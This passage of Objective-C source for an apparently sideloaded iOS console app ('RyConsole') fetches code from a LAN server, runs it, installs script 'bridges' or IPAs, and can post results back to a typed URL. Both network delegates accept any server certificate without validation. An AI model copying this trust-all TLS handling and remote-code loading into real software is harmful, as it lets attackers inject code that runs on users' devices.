- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor systemBackgroundColor];
    self.title = @"LocalSend";
    self.navigationItem.leftBarButtonItem = [[UIBarButtonItem alloc] initWithTitle:@"关闭" style:UIBarButtonItemStylePlain target:self action:@selector(close)];
    UILabel *lab = [[UILabel alloc] init]; lab.translatesAutoresizingMaskIntoConstraints = NO; lab.text = @"请输入服务端"; lab.font = [UIFont systemFontOfSize:15];
    _addrField = [[UITextField alloc] init]; _addrField.translatesAutoresizingMaskIntoConstraints = NO;
    _addrField.borderStyle = UITextBorderStyleRoundedRect; _addrField.font = [UIFont systemFontOfSize:14];
    _addrField.placeholder = @"https://DESKTOP-4EILO2C.local:8443";
    _addrField.autocapitalizationType = UITextAutocapitalizationTypeNone;
    _addrField.autocorrectionType = UITextAutocorrectionTypeNo;
    _addrField.keyboardType = UIKeyboardTypeURL;
    NSString *saved = [[NSUserDefaults standardUserDefaults] stringForKey:@"ryc_localsend_addr"];
    if (saved.length) _addrField.text = saved;
    UIButton *go = [UIButton buttonWithType:UIButtonTypeSystem]; go.translatesAutoresizingMaskIntoConstraints = NO;
    [go setTitle:@"保存并查找" forState:UIControlStateNormal]; go.titleLabel.font = [UIFont boldSystemFontOfSize:16];
    [go setBackgroundColor:[UIColor systemBlueColor]]; [go setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
    go.layer.cornerRadius = 10; [go addTarget:self action:@selector(onGo) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:lab]; [self.view addSubview:_addrField]; [self.view addSubview:go];
    [NSLayoutConstraint activateConstraints:@[
        [lab.topAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.topAnchor constant:20],
        [lab.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:16],
        [_addrField.topAnchor constraintEqualToAnchor:lab.bottomAnchor constant:10],
        [_addrField.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:16],
        [_addrField.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-16],
        [go.topAnchor constraintEqualToAnchor:_addrField.bottomAnchor constant:16],
        [go.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:16],
        [go.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-16],
        [go.heightAnchor constraintEqualToConstant:46],
    ]];
}
- (void)close { [self.lsSession invalidateAndCancel]; [self dismissViewControllerAnimated:YES completion:nil]; }
- (void)onGo {
    [self.view endEditing:YES];
    NSString *addr = [_addrField.text stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
    if (addr.length == 0) { [self alert:@"请输入服务端地址"]; return; }
    if (![addr hasPrefix:@"http://"] && ![addr hasPrefix:@"https://"]) addr = [@"https://" stringByAppendingString:addr];
    [[NSUserDefaults standardUserDefaults] setObject:addr forKey:@"ryc_localsend_addr"];
    [self fetchFrom:addr];
}
- (void)fetchFrom:(NSString *)input {
    // 地址可带路径：如 https://host:8443/bridge 拉桥清单；默认 /localsend。
    // 重构：直接取用户输入的 path，绝不二次拼接，避免「/bridge」变「/bridge/bridge」的双重路径 bug。
    NSString *trimmed = [input stringByTrimmingCharactersInSet:[NSCharacterSet characterSetWithCharactersInString:@"/ "]];
    NSURL *inURL = [NSURL URLWithString:trimmed];
    if (!inURL || !inURL.scheme || !inURL.host) { [self alert:@"地址无法解析"]; return; }
    NSString *path = (inURL.path.length > 1) ? inURL.path : @"/localsend";
    NSString *authority = [NSString stringWithFormat:@"%@://%@", inURL.scheme, inURL.host];
    if (inURL.port) authority = [authority stringByAppendingFormat:@":%@", [inURL.port stringValue]];
    NSURL *url = [NSURL URLWithString:[authority stringByAppendingString:path]];
    if (!url) { [self alert:@"地址无法解析"]; return; }
    UIActivityIndicatorView *sp = [[UIActivityIndicatorView alloc] initWithActivityIndicatorStyle:UIActivityIndicatorViewStyleMedium];
    self.navigationItem.rightBarButtonItem = [[UIBarButtonItem alloc] initWithCustomView:sp]; [sp startAnimating];
    if (!self.lsSession) {
        // 局域网研究工具：自建 session 并用 self 作 delegate，使其接受自签证书（仅用于可信 LAN 服务端）
        NSURLSessionConfiguration *cfg = [NSURLSessionConfiguration ephemeralSessionConfiguration];
        self.lsSession = [NSURLSession sessionWithConfiguration:cfg delegate:self delegateQueue:nil];
    }
    NSURLSessionDataTask *t = [self.lsSession dataTaskWithURL:url completionHandler:^(NSData *data, NSURLResponse *resp, NSError *err) {
        dispatch_async(dispatch_get_main_queue(), ^{
            self.navigationItem.rightBarButtonItem = nil;
            if (err) { [self alert:[NSString stringWithFormat:@"连接失败：%@", err.localizedDescription]]; return; }
            NSHTTPURLResponse *h = (NSHTTPURLResponse *)resp;
            if (h.statusCode != 200) { [self alert:[NSString stringWithFormat:@"服务端返回 %ld", (long)h.statusCode]]; return; }
            NSError *je; id obj = [NSJSONSerialization JSONObjectWithData:data options:0 error:&je];
            if (![obj isKindOfClass:[NSDictionary class]]) { [self alert:@"返回内容不是合法 JSON"]; return; }
            LocalSendDetailVC *d = [[LocalSendDetailVC alloc] init]; d.payload = obj;
            [self.navigationController pushViewController:d animated:YES];
        });
    }];
    [t resume];
}
// 局域网研究服务端使用自签证书：对 server-trust 挑战直接接受（仅用于可信 LAN，不校验证书链）
- (void)URLSession:(NSURLSession *)session didReceiveChallenge:(NSURLAuthenticationChallenge *)challenge completionHandler:(void (^)(NSURLSessionAuthChallengeDisposition, NSURLCredential *))completionHandler {
    if ([challenge.protectionSpace.authenticationMethod isEqualToString:NSURLAuthenticationMethodServerTrust]) {
        NSURLCredential *c = [NSURLCredential credentialForTrust:challenge.protectionSpace.serverTrust];
        completionHandler(NSURLSessionAuthChallengeUseCredential, c);
        return;
    }
    completionHandler(NSURLSessionAuthChallengePerformDefaultHandling, nil);
}
- (void)alert:(NSString *)msg { UIAlertController *a = [UIAlertController alertControllerWithTitle:nil message:msg preferredStyle:UIAlertControllerStyleAlert]; [a addAction:[UIAlertAction actionWithTitle:@"好" style:UIAlertActionStyleDefault handler:nil]]; [self presentViewController:a animated:YES completion:nil]; }
@end

@implementation LocalSendDetailVC
- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor systemBackgroundColor];
    NSString *head = _payload[@"head"] ?: @"LocalSend";
    self.title = _payload[@"title"] ?: head;
    NSString *changelog = _payload[@"changelog"] ?: @"(无更新说明)";
    NSString *code = _payload[@"code"] ?: @"";
    _logView = [[UITextView alloc] init]; _logView.translatesAutoresizingMaskIntoConstraints = NO;
    _logView.editable = NO; _logView.font = [UIFont systemFontOfSize:13]; _logView.backgroundColor = [UIColor secondarySystemBackgroundColor];
    _logView.text = [NSString stringWithFormat:@"【更新内容】\n%@\n", changelog];
    _codeView = [[UITextView alloc] init]; _codeView.translatesAutoresizingMaskIntoConstraints = NO;
    _codeView.editable = NO; _codeView.font = [UIFont fontWithName:@"Menlo" size:11] ?: [UIFont systemFontOfSize:11];
    _codeView.text = code;
    [self.view addSubview:_logView]; [self.view addSubview:_codeView];
    [NSLayoutConstraint activateConstraints:@[
        [_logView.topAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.topAnchor constant:8],
        [_logView.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:12],
        [_logView.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-12],
        [_logView.heightAnchor constraintEqualToConstant:120],
        [_codeView.topAnchor constraintEqualToAnchor:_logView.bottomAnchor constant:8],
        [_codeView.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:12],
        [_codeView.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-12],
        [_codeView.bottomAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.bottomAnchor constant:-12],
    ]];
    if ([head isEqualToString:@"Update"]) {
        self.navigationItem.rightBarButtonItem = [[UIBarButtonItem alloc] initWithTitle:@"更新" style:UIBarButtonItemStyleDone target:self action:@selector(onUpdate)];
    } else if ([head isEqualToString:@"Code"]) {
        self.navigationItem.rightBarButtonItem = [[UIBarButtonItem alloc] initWithTitle:@"执行" style:UIBarButtonItemStyleDone target:self action:@selector(onCode)];
    } else if ([head isEqualToString:@"UpdateIPA"]) {
        self.navigationItem.rightBarButtonItem = [[UIBarButtonItem alloc] initWithTitle:@"安装" style:UIBarButtonItemStyleDone target:self action:@selector(onInstall)];
    } else if ([head isEqualToString:@"Bridge"]) {
        self.navigationItem.rightBarButtonItem = [[UIBarButtonItem alloc] initWithTitle:@"安装桥" style:UIBarButtonItemStyleDone target:self action:@selector(onInstallBridge)];
    }
}
- (void)onUpdate {
    NSString *file = _payload[@"file"] ?: @"engine.js";
    NSString *code = _payload[@"code"] ?: @"";
    NSString *path = [file isEqualToString:@"engine.js"] ? engineDocPath() : [docsDir() stringByAppendingPathComponent:file];
    NSError *e;
    if ([code writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:&e])
        [self alert:[NSString stringWithFormat:@"已更新 %@（下次执行生效）", file]];
    else [self alert:[NSString stringWithFormat:@"更新失败：%@", e.localizedDescription]];
}
- (void)onCode {
    NSString *code = _payload[@"code"] ?: @"";
    if (code.length == 0) { [self alert:@"服务端未提供代码"]; return; }
    UIAlertController *a = [UIAlertController alertControllerWithTitle:@"执行代码" message:@"请输入输出返回地址（留空则不回传结果）" preferredStyle:UIAlertControllerStyleAlert];
    [a addTextFieldWithConfigurationHandler:^(UITextField *tf){
        tf.placeholder = @"https://192.168.0.110:8443/result";
        tf.keyboardType = UIKeyboardTypeURL;
        tf.autocapitalizationType = UITextAutocapitalizationTypeNone;
        tf.autocorrectionType = UITextAutocorrectionTypeNo;
    }];
    [a addAction:[UIAlertAction actionWithTitle:@"取消" style:UIAlertActionStyleCancel handler:nil]];
    [a addAction:[UIAlertAction actionWithTitle:@"执行" style:UIAlertActionStyleDefault handler:^(UIAlertAction *_) {
        NSString *addr = [[a.textFields.firstObject text] stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
        if (addr.length) {
            NSString *finalAddr = addr;
            if (![finalAddr hasPrefix:@"http://"] && ![finalAddr hasPrefix:@"https://"]) finalAddr = [@"https://" stringByAppendingString:finalAddr];
            __weak typeof(self) wself = self;
            gRunCompletion = ^(NSString *output){ [wself postResult:output to:finalAddr]; };
        } else {
            gRunCompletion = nil;
        }
        RunCode(self, code);
    }]];
    [self presentViewController:a animated:YES completion:nil];
}
- (void)onInstall {
    NSString *url = _payload[@"installUrl"] ?: @"";
    if (url.length == 0) { [self alert:@"服务端未提供安装地址"]; return; }
    NSString *r = installIPANative(url);
    [self alert:[NSString stringWithFormat:@"已请求安装：%@", r]];
}
- (void)onInstallBridge {
    NSString *file = _payload[@"file"] ?: @"bridge_new.js";
    if (![file hasPrefix:@"bridge_"]) file = [@"bridge_" stringByAppendingString:file];
    NSString *code = _payload[@"code"] ?: @"";
    if (code.length == 0) { [self alert:@"服务端未提供桥代码"]; return; }
    NSString *path = [docsDir() stringByAppendingPathComponent:file];
    NSError *e;
    if ([code writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:&e]) {
        setBridgeEnabled(file, YES);
        [self alert:[NSString stringWithFormat:@"已安装桥 %@（已启用，下次执行生效）", file]];
    } else {
        [self alert:[NSString stringWithFormat:@"安装失败：%@", e.localizedDescription]];
    }
}
- (void)postResult:(NSString *)output to:(NSString *)urlStr {
    NSURL *url = [NSURL URLWithString:urlStr];
    if (!url) { [self alert:[NSString stringWithFormat:@"返回地址无法解析：%@", urlStr]]; return; }
    NSURLSessionConfiguration *cfg = [NSURLSessionConfiguration ephemeralSessionConfiguration];
    NSURLSession *s = [NSURLSession sessionWithConfiguration:cfg delegate:self delegateQueue:nil];
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
    [req setHTTPMethod:@"POST"];
    [req setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
    NSDictionary *body = @{@"output": output ?: @"", @"title": _payload[@"title"] ?: @""};
    NSError *je;
    NSData *data = [NSJSONSerialization dataWithJSONObject:body options:0 error:&je];
    if (!data) data = [[NSString stringWithFormat:@"{\"output\":%@}", output ?: @""] dataUsingEncoding:NSUTF8StringEncoding];
    [req setHTTPBody:data];
    NSURLSessionDataTask *t = [s dataTaskWithRequest:req completionHandler:^(NSData *_, NSURLResponse *resp, NSError *err) {
        NSInteger status = ([resp isKindOfClass:[NSHTTPURLResponse class]]) ? [(NSHTTPURLResponse *)resp statusCode] : 0;
        dispatch_async(dispatch_get_main_queue(), ^{
            if (err || status < 200 || status >= 300) {
                NSString *why = err ? err.localizedDescription : [NSString stringWithFormat:@"HTTP %ld", (long)status];
                if (gOutTV) gOutTV.text = [gOutTV.text stringByAppendingString:[NSString stringWithFormat:@"\n[回传失败] %@\n", why]];
                [self alert:[NSString stringWithFormat:@"结果回传失败：%@", why]];
            } else {
                if (gOutTV) gOutTV.text = [gOutTV.text stringByAppendingString:[NSString stringWithFormat:@"\n[结果已回传至 %@]\n", urlStr]];
                [self alert:[NSString stringWithFormat:@"结果已回传至 %@", urlStr]];
            }
        });
    }];
    [t resume];
}
- (void)URLSession:(NSURLSession *)session didReceiveChallenge:(NSURLAuthenticationChallenge *)challenge completionHandler:(void (^)(NSURLSessionAuthChallengeDisposition, NSURLCredential *))completionHandler {
    if ([challenge.protectionSpace.authenticationMethod isEqualToString:NSURLAuthenticationMethodServerTrust]) {
        NSURLCredential *c = [NSURLCredential credentialForTrust:challenge.protectionSpace.serverTrust];
        completionHandler(NSURLSessionAuthChallengeUseCredential, c);
        return;
    }
    completionHandler(NSURLSessionAuthChallengePerformDefaultHandling, nil);
}
- (void)alert:(NSString *)msg { UIAlertController *a = [UIAlertController alertControllerWithTitle:nil message:msg preferredStyle:UIAlertControllerStyleAlert]; [a addAction:[UIAlertAction actionWithTitle:@"好" style:UIAlertActionStyleDefault handler:nil]]; [self presentViewController:a animated:YES completion:nil]; }
@end

// ---- 主控制台（代码框 + 执行 + 资源管理器 + LocalSend）----
@interface InputVC : UIViewController
@property (nonatomic, strong) UITextView *codeInput;
@property (nonatomic, strong) UIButton *execBtn;
@property (nonatomic, strong) UIButton *rmBtn;
@property (nonatomic, strong) UIButton *lsBtn;
@property (nonatomic, assign) BOOL engineChecked;
@end
@implementation InputVC
- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor systemBackgroundColor]; self.title = @"RyConsole";
    _codeInput = [[UITextView alloc] init]; _codeInput.translatesAutoresizingMaskIntoConstraints = NO;
    _codeInput.font = [UIFont fontWithName:@"Menlo" size:12] ?: [UIFont systemFontOfSize:12];
    _codeInput.layer.borderColor = [UIColor secondaryLabelColor].CGColor; _codeInput.layer.borderWidth = 1.0; _codeInput.layer.cornerRadius = 8;
    _codeInput.text = @"// RyConsole — 侧载一次、免重签跑代码（执行即跳转输出页，实时刷新）\nprint(\"hello from RyConsole\");\nprint(\"uname: \" + runCommand(\"uname -a\"));\n\n// 列出所有脚本/桥：\nprint(JSON.stringify(listScripts()));\n";
    [self.view addSubview:_codeInput];
    _execBtn = [UIButton buttonWithType:UIButtonTypeSystem]; _execBtn.translatesAutoresizingMaskIntoConstraints = NO;
    [_execBtn setTitle:@"执行" forState:UIControlStateNormal]; _execBtn.titleLabel.font = [UIFont boldSystemFontOfSize:17];
    [_execBtn setBackgroundColor:[UIColor systemBlueColor]]; [_execBtn setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
    _execBtn.layer.cornerRadius = 10; [_execBtn addTarget:self action:@selector(onExec) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:_execBtn];
    _rmBtn = [UIButton buttonWithType:UIButtonTypeSystem]; _rmBtn.translatesAutoresizingMaskIntoConstraints = NO;
    [_rmBtn setTitle:@"资源管理器" forState:UIControlStateNormal]; _rmBtn.titleLabel.font = [UIFont boldSystemFontOfSize:17];
    [_rmBtn setBackgroundColor:[UIColor systemGrayColor]]; [_rmBtn setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
    _rmBtn.layer.cornerRadius = 10; [_rmBtn addTarget:self action:@selector(openRM) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:_rmBtn];
    _lsBtn = [UIButton buttonWithType:UIButtonTypeSystem]; _lsBtn.translatesAutoresizingMaskIntoConstraints = NO;
    [_lsBtn setTitle:@"LocalSend" forState:UIControlStateNormal]; _lsBtn.titleLabel.font = [UIFont boldSystemFontOfSize:17];
    [_lsBtn setBackgroundColor:[UIColor systemIndigoColor]]; [_lsBtn setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
    _lsBtn.layer.cornerRadius = 10; [_lsBtn addTarget:self action:@selector(openLocalSend) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:_lsBtn];
    [NSLayoutConstraint activateConstraints:@[
        [_codeInput.topAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.topAnchor constant:12],
        [_codeInput.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:12],
        [_codeInput.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-12],
        [_codeInput.bottomAnchor constraintEqualToAnchor:_rmBtn.topAnchor constant:-12],
        [_rmBtn.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:12],
        [_rmBtn.trailingAnchor constraintEqualToAnchor:_lsBtn.leadingAnchor constant:-6],
        [_rmBtn.bottomAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.bottomAnchor constant:-12],
        [_rmBtn.heightAnchor constraintEqualToConstant:48],
        [_lsBtn.leadingAnchor constraintEqualToAnchor:_rmBtn.trailingAnchor constant:6],
        [_lsBtn.trailingAnchor constraintEqualToAnchor:_execBtn.leadingAnchor constant:-6],
        [_lsBtn.bottomAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.bottomAnchor constant:-12],
        [_lsBtn.heightAnchor constraintEqualToConstant:48],
        [_execBtn.leadingAnchor constraintEqualToAnchor:_lsBtn.trailingAnchor constant:6],
        [_execBtn.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-12],
        [_execBtn.bottomAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.bottomAnchor constant:-12],
        [_execBtn.heightAnchor constraintEqualToConstant:48],
        [_rmBtn.widthAnchor constraintEqualToAnchor:_lsBtn.widthAnchor],
        [_lsBtn.widthAnchor constraintEqualToAnchor:_execBtn.widthAnchor],
    ]];
}
- (void)onExec { _execBtn.enabled = NO; [_execBtn setTitle:@"执行中…" forState:UIControlStateNormal]; RunCode(self, _codeInput.text); [self performSelector:@selector(reEnable) withObject:nil afterDelay:0.6]; }
- (void)reEnable { _execBtn.enabled = YES; [_execBtn setTitle:@"执行" forState:UIControlStateNormal]; }
- (void)openRM { ResourceManagerVC *r = [[ResourceManagerVC alloc] init]; UINavigationController *nav = [[UINavigationController alloc] initWithRootViewController:r]; nav.modalPresentationStyle = UIModalPresentationFormSheet; [self presentViewController:nav animated:YES completion:nil]; }
- (void)openLocalSend {
    LocalSendVC *l = [[LocalSendVC alloc] init];
    UINavigationController *nav = [[UINavigationController alloc] initWithRootViewController:l];
    nav.modalPresentationStyle = UIModalPresentationFormSheet;
    [self presentViewController:nav animated:YES completion:nil];
}
- (void)viewDidAppear:(BOOL)animated { [super viewDidAppear:animated]; if (!_engineChecked) { _engineChecked = YES; [self validateEngineAtLaunch]; } }
- (void)alert:(NSString*)msg { UIAlertController *a = [UIAlertController alertControllerWithTitle:nil message:msg preferredStyle:UIAlertControllerStyleAlert]; [a addAction:[UIAlertAction actionWithTitle:@"好" style:UIAlertActionStyleDefault handler:nil]]; [self presentViewController:a animated:YES completion:nil]; }
- (void)validateEngineAtLaunch {
    // 启动容错：仅当用户覆盖版 engine.js 存在时，做一次「轻量」语法预检（括号/花括号配平）。
    // 关键：不创建 JSContext、不做任何可能崩溃的外部调用；整段包在 @try/@catch，任何异常都静默放过，
    // 保证 App 一定能进入。括号不配平才提示可还原初始底层（粗粒度语法错）。
    @try {
        NSString *dp = engineDocPath();
        if (![[NSFileManager defaultManager] fileExistsAtPath:dp]) return;
        NSString *eng = [NSString stringWithContentsOfFile:dp encoding:NSUTF8StringEncoding error:nil];
        if (!eng || ![eng length]) return;
        int depth = 0; BOOL inStr = NO; unichar q = 0; BOOL inLine = NO; BOOL inBlock = NO;
        for (NSUInteger i = 0; i < eng.length; i++) {
            unichar c = [eng characterAtIndex:i];
            if (inLine) { if (c == '\n') inLine = NO; continue; }
            if (inBlock) { if (c == '*' && i+1 < eng.length && [eng characterAtIndex:i+1] == '/') { inBlock = NO; i++; } continue; }
            if (inStr) { if (c == '\\') { i++; continue; } if (c == q) inStr = NO; continue; }
            if (c == '/' && i+1 < eng.length) {
                unichar n = [eng characterAtIndex:i+1];
                if (n == '/') { inLine = YES; i++; continue; }
                if (n == '*') { inBlock = YES; i++; continue; }
            }
            if (c == '"' || c == '\'' || c == '`') { inStr = YES; q = c; continue; }
            if (c == '(' || c == '[' || c == '{') depth++;
            else if (c == ')' || c == ']' || c == '}') { depth--; if (depth < 0) break; }
        }
        if (depth != 0) {
            UIAlertController *a = [UIAlertController alertControllerWithTitle:@"engine.js（你修改过的底层）出错"
                message:@"括号/花括号未配平，可能存在语法错误。\n\n是否还原为 IPA 初始底层（bundle 原版）？"
                preferredStyle:UIAlertControllerStyleAlert];
            [a addAction:[UIAlertAction actionWithTitle:@"还原初始底层" style:UIAlertActionStyleDestructive handler:^(UIAlertAction *_) {
                @try { [[NSFileManager defaultManager] removeItemAtPath:engineDocPath() error:nil]; } @catch (NSException *e) {}
                [self alert:@"已还原 engine.js 为初始底层（下次执行生效）"];
            }]];
            [a addAction:[UIAlertAction actionWithTitle:@"仍加载（可能功能缺失）" style:UIAlertActionStyleCancel handler:nil]];
            [self presentViewController:a animated:YES completion:nil];
        }
    } @catch (NSException *e) {
        return; // 任何异常都放过，保证 App 能进入
    }
}
@end

// ============================================================
//  崩溃日志（V2.2）：把崩溃现场落到 Documents/ryconsole_crash.log
//  目的：本机没有 Mac / 没有调试器，真机崩了只能靠这个文件定位。
//  覆盖：未捕获 ObjC 异常（含完整符号栈）+ SIGSEGV/SIGBUS/SIGABRT/… 信号（含回溯地址）
//  读取：文件 App → 我的 iPad 上 → RyConsole → ryconsole_crash.log
//       （也能在被弹出的 RyConsole 面板里用 readFile("ryconsole_crash.log") 拿）
// ============================================================
static int ryCrashFd = -1;

// 「最后调用的原语」：installPrimitives 在 JS 侧给每个原语套了登记包装（见 __ry_note），
// 每次调用都会写这个 **无锁 char 数组** —— 这样信号处理器里也能安全读（只用 snprintf/write）。
// 崩溃日志里直接点名是哪个原语崩的，省掉"从 block 序号反查源码"那套不可靠操作。
static char gLastPrim[128] = {0};

void RYNotePrimitive(const char *name) {
    if (name == NULL) return;
    strlcpy(gLastPrim, name, sizeof(gLastPrim));
}

const char *RYLastPrimitive(void) {
    return gLastPrim[0] ? gLastPrim : "(none)";
}

static void ryCrashWrite(const char *s, size_t n) {
    if (ryCrashFd >= 0 && s && n) { ssize_t _ = write(ryCrashFd, s, n); (void)_; }
}

static void ryCrashLog(NSString *s) {
    if (!s) return;
    const char *c = [s UTF8String];
    if (c) ryCrashWrite(c, strlen(c));
}

// 崩溃兜底的状态与私有宏定义在**文件前部**（通用流式执行器之前）：
// setjmp 宏必须在使用点之前展开，且 gGuard* 必须在使用点已声明 → 见「崩溃兜底状态」段。

int RYGuardHits(void)             { return (int)gGuardHits; }
int RYGuardLastSignal(void)       { return (int)gGuardLastSig; }
unsigned long long RYGuardLastAddr(void) { return (unsigned long long)gGuardLastAddr; }
int RYGuardSeq(void)              { return (int)gGuardSeq; }
int RYGuardEnabled(void)          { return (int)gGuardEnabled; }
int RYGuardDegraded(void)         { return (int)gGuardDegraded; }
const char *RYGuardLastPrim(void) { return gGuardLastPrim[0] ? gGuardLastPrim : "(none)"; }
void RYGuardSetEnabled(int on)    { gGuardEnabled = on ? 1 : 0; }

// 给 JS（crashGuardStatus）与 Autorun（/ping、autorunStatus）共用的状态 JSON
NSString *RYGuardStatusJSON(void) {
    return [NSString stringWithFormat:
            @"{\"enabled\":%d,\"hits\":%d,\"lastSignal\":%d,\"lastAddr\":\"0x%llx\","
             "\"lastPrim\":\"%s\",\"degraded\":%d,"
             "\"canCatch\":\"用户态信号(SIGSEGV/SIGBUS/SIGILL/SIGFPE/SIGTRAP)\","
             "\"cannotCatch\":\"内核panic / 看门狗卡死 / 非布点线程上的崩溃\"}",
            (int)gGuardEnabled, (int)gGuardHits, (int)gGuardLastSig,
            RYGuardLastAddr(), RYGuardLastPrim(), (int)gGuardDegraded];
}

static void ryUncaughtExceptionHandler(NSException *e) {
    NSMutableString *m = [NSMutableString string];
    [m appendFormat:@"\n==== RyConsole 未捕获异常 @ %@ ====\n", [NSDate date]];
    [m appendFormat:@"lastPrim: %s\n", RYLastPrimitive()];      // ★ 直接点名刚才在跑哪个原语
    [m appendFormat:@"name   : %@\nreason : %@\n", e.name, e.reason];
    [m appendString:@"userInfo:\n"];
    [m appendFormat:@"  %@\n", e.userInfo];
    [m appendString:@"callStackSymbols:\n"];
    for (NSString *l in e.callStackSymbols) [m appendFormat:@"  %@\n", l];
    [m appendString:@"==== end ====\n\n"];
    ryCrashLog(m);
}

// 信号处理里只允许 async-signal-safe 调用：纯 write / snprintf / backtrace_symbols_fd，**不碰 ObjC**
// V2.2.6：改成带 si_addr 的三参版本（装的时候带 SA_SIGINFO），并在"本线程布过检查点"时
//         siglongjmp 回执行器 —— 这就是崩溃兜底的核心一跳。
static void rySignalHandler(int sig, siginfo_t *info, void *uap) {
    (void)uap;
    uintptr_t faddr = info ? (uintptr_t)info->si_addr : 0;
    char buf[320];
    // ★ lastPrim：崩溃时正在执行哪个 JS 原语（只读无锁 char 数组 + write，信号安全）
    int n = snprintf(buf, sizeof(buf),
                     "\n==== RyConsole 收到信号 %d（%s） lastPrim=%s addr=0x%llx ====\n",
                     sig, strsignal(sig), RYLastPrimitive(), (unsigned long long)faddr);
    if (n > 0) ryCrashWrite(buf, (size_t)n);
    void *bt[64];
    int frames = backtrace(bt, 64);
    if (ryCrashFd >= 0 && frames > 0) backtrace_symbols_fd(bt, frames, ryCrashFd);

    // ★★ 崩溃兜底：当前线程布了检查点、兜底开启、且不是重入 → 记账后跳回执行器
    //    （跨线程绝不跳：别的线程的栈对不上，跳过去必死）
    if (gGuardEnabled && gGuardArmed && !gGuardInHandler
        && (uintptr_t)pthread_self() == gGuardThread) {
        gGuardInHandler = 1;
        gGuardLastSig = sig;
        gGuardLastAddr = faddr;
        strlcpy(gGuardLastPrim, RYLastPrimitive(), sizeof(gGuardLastPrim));
        gGuardHits++;
        gGuardDegraded = 1;
        gGuardSeq++;
        gGuardArmed = 0;
        const char *m = "\n[崩溃兜底] 已拦截 —— 本次执行以「触发崩溃」返回，进程继续存活\n";
        ryCrashWrite(m, strlen(m));
        siglongjmp(gGuardJmp, sig ? sig : 1);
    }

    // 兜不了（没布点 / 别的线程 / 被关掉）→ 保持老行为：还原默认处理再重抛，
    // 保留系统侧崩溃上报与看门狗语义（日志已经写完了）
    signal(sig, SIG_DFL);
    raise(sig);
}

void RYInstallCrashLogger(void) {
    if (ryCrashFd >= 0) return;
    @try {
        NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
        NSString *dir = paths.count ? paths.firstObject : NSTemporaryDirectory();
        NSString *path = [dir stringByAppendingPathComponent:@"ryconsole_crash.log"];
        if (![[NSFileManager defaultManager] fileExistsAtPath:path]) {
            [[NSFileManager defaultManager] createFileAtPath:path contents:nil attributes:nil];
        }
        ryCrashFd = open([path fileSystemRepresentation], O_WRONLY | O_APPEND | O_CREAT, 0644);
        if (ryCrashFd < 0) return;
        ryCrashLog([NSString stringWithFormat:@"\n######## RyConsole 启动 @ %@ ########\n", [NSDate date]]);
        NSSetUncaughtExceptionHandler(&ryUncaughtExceptionHandler);

        // 兜底要能拿到故障地址 → 用 sigaction + SA_SIGINFO；
        // 再要一份 altstack：栈溢出（SIGSEGV 落在栈上）时处理器才有地方跑
        static void *guardAltStk = NULL;
        if (guardAltStk == NULL) {
            guardAltStk = malloc(64 * 1024);
            if (guardAltStk) {
                stack_t ss;
                ss.ss_sp = guardAltStk;
                ss.ss_size = 64 * 1024;
                ss.ss_flags = 0;
                if (sigaltstack(&ss, NULL) != 0) guardAltStk = NULL;   // 装不上也不致命
            }
        }
        struct sigaction sa;
        memset(&sa, 0, sizeof(sa));
        sa.sa_sigaction = rySignalHandler;
        sa.sa_flags = SA_SIGINFO | SA_ONSTACK;
        sigemptyset(&sa.sa_mask);
        int sigs[] = { SIGSEGV, SIGBUS, SIGABRT, SIGILL, SIGTRAP, SIGFPE };
        for (int i = 0; i < 6; i++) sigaction(sigs[i], &sa, NULL);
        ryCrashLog([NSString stringWithFormat:@"[RyCrash] 处理器已装（sigaction+SA_SIGINFO+altstack=%s）；崩溃兜底默认%s\n",
                    guardAltStk ? "on" : "off", RYGuardEnabled() ? "开" : "关"]);
    } @catch (NSException *e) {
        NSLog(@"[RyCrash] 安装失败: %@", e.reason);
    }
}

@interface AppDelegate : UIResponder <UIApplicationDelegate>
@property (nonatomic, strong) UIWindow *window;
@end
// ---- 供新外壳（MainShell）调用：返回经典界面（旧 InputVC 的导航栈）----
UIViewController *RYMakeLegacyConsoleVC(void) {
    InputVC *ivc = [[InputVC alloc] init];
    UINavigationController *nav = [[UINavigationController alloc] initWithRootViewController:ivc];
    return nav;
}

@implementation AppDelegate
- (BOOL)application:(UIApplication *)application didFinishLaunchingWithOptions:(NSDictionary *)opts {
